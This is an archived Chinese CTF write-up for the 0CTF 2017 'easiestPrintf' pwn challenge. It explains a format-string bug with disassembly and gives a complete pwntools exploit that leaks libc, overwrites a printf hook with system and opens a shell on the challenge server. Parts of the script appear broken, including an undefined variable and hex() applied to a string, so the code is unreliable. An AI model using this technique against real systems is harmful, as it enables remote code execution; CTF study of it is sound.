---
title: 2017年 0CTF---部分Pwn writeup // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2017-0CTF-Pwn.html
published_at: '2017-03-28'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 最近比赛有点多...拖到今天才开始写
license: 版权归原作者所有
content_hash: sha256:b681e01cf1b6c624cf919ae4a820fccaeb71a571474dbc449b007138b3a009df
---

> **原文标题**：2017年 0CTF---部分Pwn writeup // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2017-0CTF-Pwn.html>
> **发布日期**：2017-03-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20170329

easiestPrintf

这个题目让我想起了 之前做过的 [oneshoot](http://bestwing.me/2016/12/30/one-gadget-rce/)。
先说下题目保护是全开的。然后我们开始分析下程序。
[![](http://i2.muimg.com/567571/df0a2c2d9c76df32.png)](http://i2.muimg.com/567571/df0a2c2d9c76df32.png)

printf 后面直接跟了exit，由于保护全开，我们不能去修改 返回地址或者exit的got表。

在libc我们仔细看来printf函数：

```c++
int printf(int a1, ...)
{
  va_list va; // [sp+24h] [bp+8h]@1

  va_start(va, a1);
  return vfprintf((int)stdout, a1, (int)va);
}
```

上图是一个任意地址泄漏。
[![](http://i1.piimg.com/567571/5a6f350e07eb6d9d.png)](http://i1.piimg.com/567571/5a6f350e07eb6d9d.png)
这里有一个很明显的漏洞–格式化串漏洞

```as
.text:08048811 ; ---------------------------------------------------------------------------
.text:08048811
.text:08048811 loc_8048811:                            ; CODE XREF: leave+89j
.text:08048811                 nop
.text:08048812
.text:08048812 loc_8048812:                            ; CODE XREF: leave+9Ej
.text:08048812                 sub     esp, 0Ch
.text:08048815                 lea     eax, [ebp+s]
.text:0804881B                 push    eax             ; format
.text:0804881C                 call    printf
.text:08048821                 add     esp, 10h
.text:08048824                 sub     esp, 0Ch
.text:08048827                 push    0               ; status
.text:08048829                 call    _exit
.text:08048829 leave           endp
.text:08048829
```

仔细观察，我们发现printf，实质上是调用了`vfprintf((int)stdout, a1, (int)va)`,
[![](http://i2.muimg.com/567571/3b86753cbe700314.png)](http://i2.muimg.com/567571/3b86753cbe700314.png)
如果 dword_1AC768和func_hook + 4 * char_size) 这两个位置的存储的数据为0，那么会进入到正常的流程，那么我就可以从libc中控制流程。

之后做的时候，发现别人特别好的一个方法，那就是

---

不需要自己%x这样来计算测试偏移值，直接用pwntools中的fmtstr_payload来生成

---

[![](http://i4.buimg.com/567571/21e45ef15617a1cb.png)](http://i4.buimg.com/567571/21e45ef15617a1cb.png)

```py
#!/usr/bin/env python2.7
# -*- coding:utf-8 -*-

from pwn import *
debug = 1
if debug:
	libc = ELF('libc.so.6_0ed9bad239c74870ed2db31c735132ce')
	context.log_level = 'info'
	io = remote("127.0.0.1",10002)
else:
	io = remote("202.120.7.210",12321)
io.recvuntil("Which address you wanna read:\n")
io.sendline(str(0x804A044))  # .bss:0804A044 stdout@@GLIBC_2_0 dd
stdout_addr = hex(io.recvline().rstrip())
libcbase = stdout_addr - libc.symbols['_IO_2_1_stdout_']
system = libc.symbols['system'] + libcbase
log.info('stdout addr :%#x' % stdout_addr)
log.info('libcbase : %#x' %libcbase)
log.info('system addr: %#x' %system)
io.recvuntil("Good Bye\n")
write = {d + 148: 0x0804A570 - 0x1c, 0x0804A570: system + 1} #:0004A570 __printf_fp     endp
payload = '/bin/sh;'
payload += fmtstr_payload(9, write, len(payload), 'byte')
log.info('len: %d' % len(payload))

io.sendline(payload)
io.interactive()
```

EOFCHECKSUM_OK
